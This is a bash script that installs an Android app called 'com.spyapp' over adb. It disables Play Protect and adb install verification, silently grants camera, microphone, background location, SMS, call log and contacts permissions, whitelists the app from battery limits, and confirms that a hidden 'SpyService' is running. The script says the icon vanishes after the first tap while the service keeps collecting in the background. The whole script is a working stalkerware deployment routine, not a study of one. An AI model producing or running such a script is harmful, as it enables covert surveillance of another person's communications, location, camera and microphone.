#!/bin/bash

# Complete fresh installation script

echo "🔄 Fresh Installation Script"
echo "============================="
echo ""

# Wait for device
echo "📱 Waiting for device..."
adb wait-for-device
echo "✅ Device connected"
echo ""

# Uninstall completely
echo "🗑️  Uninstalling old version..."
adb uninstall com.spyapp 2>/dev/null || echo "No previous installation found"
echo ""

# Install fresh APK
echo "📦 Installing fresh APK..."
adb install app/build/outputs/apk/debug/app-debug.apk

if [ $? -ne 0 ]; then
    echo "❌ Installation failed!"
    exit 1
fi
echo "✅ Installed"
echo ""

# Disable Play Protect
echo "🛡️  Disabling Play Protect..."
adb shell settings put global package_verifier_enable 0
adb shell settings put global verifier_verify_adb_installs 0
echo "✅ Play Protect disabled"
echo ""

# Grant permissions
echo "🔑 Granting permissions..."
adb shell pm grant com.spyapp android.permission.CAMERA
adb shell pm grant com.spyapp android.permission.RECORD_AUDIO
adb shell pm grant com.spyapp android.permission.ACCESS_FINE_LOCATION
adb shell pm grant com.spyapp android.permission.ACCESS_COARSE_LOCATION
adb shell pm grant com.spyapp android.permission.ACCESS_BACKGROUND_LOCATION
adb shell pm grant com.spyapp android.permission.READ_SMS
adb shell pm grant com.spyapp android.permission.READ_CALL_LOG
adb shell pm grant com.spyapp android.permission.READ_CONTACTS
adb shell pm grant com.spyapp android.permission.READ_PHONE_STATE
adb shell pm grant com.spyapp android.permission.READ_EXTERNAL_STORAGE
adb shell pm grant com.spyapp android.permission.WRITE_EXTERNAL_STORAGE
echo "✅ Permissions granted"
echo ""

# Disable battery optimization
echo "🔋 Disabling battery optimization..."
adb shell dumpsys deviceidle whitelist +com.spyapp
echo "✅ Battery optimization disabled"
echo ""

# Launch MainActivity
echo "🚀 Launching MainActivity..."
adb shell am start -n com.spyapp/.MainActivity
sleep 2
echo ""

# Check service
echo "🔍 Checking service status..."
if adb shell dumpsys activity services | grep -q "SpyService"; then
    echo "✅ SpyService is RUNNING!"
    echo ""
    echo "============================="
    echo "✅ Installation SUCCESS!"
    echo "============================="
    echo ""
    echo "📊 Monitor logs:"
    echo "   adb logcat -s SpyService GpsCollector"
    echo ""
    echo "📱 The app icon will disappear after first tap"
    echo "   Service will continue running in background"
else
    echo "⚠️  SpyService not detected yet"
    echo ""
    echo "Try manually:"
    echo "1. Tap the app icon on your phone"
    echo "2. Run: adb logcat -s SpyService"
fi
